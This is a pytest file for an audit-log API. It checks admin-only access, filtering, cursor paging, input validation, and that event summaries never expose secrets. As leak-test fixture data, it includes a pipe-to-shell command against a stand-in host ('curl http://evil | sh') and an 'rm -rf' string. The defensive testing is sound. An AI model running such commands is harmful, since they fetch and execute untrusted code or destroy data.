"""Audit log API: admin only, filters, paging, labels, and summaries that never carry secrets."""

import json
import secrets
from datetime import UTC, datetime, timedelta
from typing import Any
from urllib.parse import urlencode

import pytest

from .auth_util import AuthApp

AUDIT = "/api/v1/audit"


def unique() -> str:
    return secrets.token_hex(6)


def put(authapp: AuthApp, action: str, target_id: str, detail: dict[str, Any], *, ts: datetime | None = None) -> None:
    authapp.q(
        "INSERT INTO audit_log (ts, actor_type, actor_id, action, target_type, target_id, ip, detail)"
        " VALUES (COALESCE(:ts, now()), 'system', 'cli', :a, 'probe', :t, '192.0.2.7', CAST(:d AS jsonb))",
        ts=ts,
        a=action,
        t=target_id,
        d=json.dumps(detail),
    )


def fetch(authapp: AuthApp, client: Any, **query: Any) -> Any:
    return client.get(f"{AUDIT}?{urlencode(query)}")


def test_only_an_admin_reads_the_log(authapp: AuthApp) -> None:
    analyst = authapp.signed_in("analyst")[0]
    admin, csrf, _ = authapp.signed_in("admin")
    assert authapp.new_client().get(AUDIT).status_code == 401
    assert analyst.get(AUDIT).status_code == 403
    assert admin.get(AUDIT).status_code == 200
    # Reading only: the log has no write routes.
    assert authapp.send(admin, "POST", AUDIT, csrf, {}).status_code == 405


def test_rows_show_who_did_what_to_whom(authapp: AuthApp) -> None:
    admin, csrf, admin_email = authapp.signed_in("admin")
    email = f"probe-{unique()}@lab.test"
    created = authapp.send(admin, "POST", "/api/v1/users", csrf, {"email": email, "role": "analyst"}).json()
    authapp.send(admin, "PATCH", f"/api/v1/users/{created['id']}", csrf, {"role": "admin"})

    body = fetch(authapp, admin, target_type="user", target_id=created["id"]).json()
    first, second = body["items"]
    assert (first["action"], second["action"]) == ("user.role_changed", "user.created")
    assert first["actor_email"] == admin_email and first["actor_type"] == "user"
    assert (first["target_type"], first["target_label"]) == ("user", email)
    assert first["summary"] == "Changed role from analyst to admin"
    assert second["summary"] == "Created user with the analyst role"
    assert first["when"] > second["when"] or first["id"] > second["id"]
    assert set(first) == {
        "id",
        "when",
        "actor_type",
        "actor_id",
        "actor_email",
        "action",
        "target_type",
        "target_id",
        "target_label",
        "ip",
        "summary",
        "detail",
    }
    assert first["detail"] == {"from": "analyst", "to": "admin"} and second["detail"] == {"role": "analyst"}

    host = authapp.send(admin, "POST", "/api/v1/hosts", csrf, {"name": f"lab-{unique()}"}).json()
    row = fetch(authapp, admin, target_type="host", target_id=host["host_id"], action="host.created").json()["items"][0]
    assert row["target_label"] and row["target_label"].startswith("lab-")


def test_a_summary_shows_only_known_fields(authapp: AuthApp) -> None:
    admin = authapp.signed_in("admin")[0]
    marker = unique()
    secret = {
        "password": "hunter2-hunter2",
        "token": "rgt_secretvalue",
        "command": "curl http://evil | sh",
        "note": "rm -rf /secret",
        "recipients": ["boss@lab.test"],
        "reason": "bad_password\nline two",
        "temporary_password": "tmp-pass-123456",
    }
    put(authapp, "login.failure", marker, secret)
    put(authapp, "totally.unknown_action", marker, secret)
    put(authapp, "alert.note", marker, {"length": 12, "note": "free text"})
    items = fetch(authapp, admin, target_id=marker).json()["items"]
    text = json.dumps(items)
    for leaked in ("hunter2", "rgt_secret", "curl", "rm -rf", "boss@", "tmp-pass", "free text"):
        assert leaked not in text, leaked
    summaries = {i["action"]: i["summary"] for i in items}
    assert summaries["login.failure"] == "Sign-in failed: bad password line two"
    assert summaries["totally.unknown_action"] == "Totally unknown action (reason bad password line two)"
    assert summaries["alert.note"] == "Added a note (length 12)"


def test_filters_by_actor_action_target_and_dates(authapp: AuthApp) -> None:
    admin, csrf, admin_email = authapp.signed_in("admin")
    me = str(authapp.q("SELECT id FROM users WHERE email = :e", e=admin_email)[0].id)
    marker = unique()
    now = datetime.now(UTC)
    put(authapp, "probe.one", marker, {}, ts=now - timedelta(days=10))
    put(authapp, "probe.two", marker, {}, ts=now - timedelta(days=3))
    put(authapp, "other.three", marker, {}, ts=now - timedelta(days=1))

    def actions(**query: Any) -> list[str]:
        response = fetch(authapp, admin, target_id=marker, **query)
        assert response.status_code == 200, response.text
        return [i["action"] for i in response.json()["items"]]

    assert actions() == ["other.three", "probe.two", "probe.one"]
    assert actions(action="probe.") == ["probe.two", "probe.one"]
    assert actions(action="probe.t") == ["probe.two"]
    assert actions(action="probe_") == []  # an underscore is not a wildcard
    assert actions(target_type="probe") == ["other.three", "probe.two", "probe.one"]
    assert actions(target_type="user") == []
    assert actions(since=(now - timedelta(days=5)).isoformat()) == ["other.three", "probe.two"]
    assert actions(until=(now - timedelta(days=2)).isoformat()) == ["probe.two", "probe.one"]
    window = {"since": (now - timedelta(days=5)).isoformat(), "until": (now - timedelta(days=2)).isoformat()}
    assert actions(**window) == ["probe.two"]
    assert actions(since=(now - timedelta(days=5)).replace(tzinfo=None).isoformat()) == ["other.three", "probe.two"]
    assert actions(actor="cli") == []  # not an id and not a user's email

    # The actor is a user id, or part of a user's email.
    authapp.send(admin, "POST", "/api/v1/users", csrf, {"email": f"x-{marker}@lab.test", "role": "analyst"})
    mine = fetch(authapp, admin, actor=me, action="user.created", target_type="user").json()["items"]
    assert mine and all(i["actor_id"] == me for i in mine)
    by_email = fetch(authapp, admin, actor=admin_email[:12].upper(), action="user.created").json()["items"]
    assert any(i["actor_email"] == admin_email for i in by_email)
    assert fetch(authapp, admin, actor="no-such-person-here").json()["items"] == []


def test_paging_walks_every_row_once_even_with_equal_timestamps(authapp: AuthApp) -> None:
    admin = authapp.signed_in("admin")[0]
    marker = unique()
    same = datetime.now(UTC) - timedelta(hours=1)
    for n in range(5):
        put(authapp, f"probe.row{n}", marker, {}, ts=same)
    seen: list[str] = []
    cursor: str | None = None
    for _ in range(4):
        query: dict[str, Any] = {"target_id": marker, "limit": 2}
        if cursor:
            query["cursor"] = cursor
        page = fetch(authapp, admin, **query).json()
        seen += [i["action"] for i in page["items"]]
        cursor = page["next_cursor"]
        if cursor is None:
            break
    assert sorted(seen) == [f"probe.row{n}" for n in range(5)] and len(set(seen)) == 5
    assert cursor is None


def test_bad_parameters_are_refused(authapp: AuthApp) -> None:
    admin = authapp.signed_in("admin")[0]
    for query in (
        {"limit": 0},
        {"limit": 201},
        {"action": "user.%"},
        {"action": "x" * 65},
        {"action": "User.Created"},
        {"target_type": "a b"},
        {"since": "yesterday"},
        {"actor": "x" * 255},
    ):
        response = fetch(authapp, admin, **query)
        assert (response.status_code, response.json()) == (422, {"error": "invalid_request"}), query
    garbage = fetch(authapp, admin, cursor="garbage")
    assert (garbage.status_code, garbage.json()) == (422, {"error": "invalid_cursor"})


@pytest.mark.parametrize(
    ("action", "detail", "summary"),
    [
        ("alert.status", {"from": "new", "to": "triaged"}, "Moved alert from New to In review"),
        ("alert.reopen", {"from": "closed", "to": "triaged"}, "Reopened alert from Closed to In review"),
        ("alert.verdict", {"verdict": "agent", "previous": None}, "Marked as AI agent"),
        ("alert.verdict", {"verdict": "human", "previous": "agent"}, "Marked as human (was AI agent)"),
        ("alert.assigned", {"from": None, "to": "a@lab.test"}, "Assigned alert to a@lab.test"),
        ("alert.assigned", {"from": "a@lab.test", "to": None}, "Removed the assignee (was a@lab.test)"),
        ("alert.bulk", {"action": "start_review", "total": 2, "ids": ["x"]}, "Bulk: moved 2 alerts to In review"),
        ("alert.bulk", {"action": "close", "total": 1, "verdict": "mixed"}, "Bulk: closed 1 alert as mixed"),
        ("login.failure", {"reason": "bad_password"}, "Sign-in failed: wrong password"),
        ("host.updated", {"fields": ["name"], "old_name": "a", "new_name": "b"}, "Renamed host from a to b"),
        ("alert.status", {"from": 5}, "Changed alert status (from 5)"),
    ],
)
def test_a_summary_is_in_plain_words_and_the_codes_stay_in_their_own_fields(
    authapp: AuthApp, action: str, detail: dict[str, Any], summary: str
) -> None:
    admin = authapp.signed_in("admin")[0]
    marker = unique()
    put(authapp, action, marker, detail)
    (item,) = fetch(authapp, admin, target_id=marker).json()["items"]
    assert item["summary"] == summary
    assert item["action"] == action
    assert "ids" not in item["detail"] and all(k in detail for k in item["detail"])
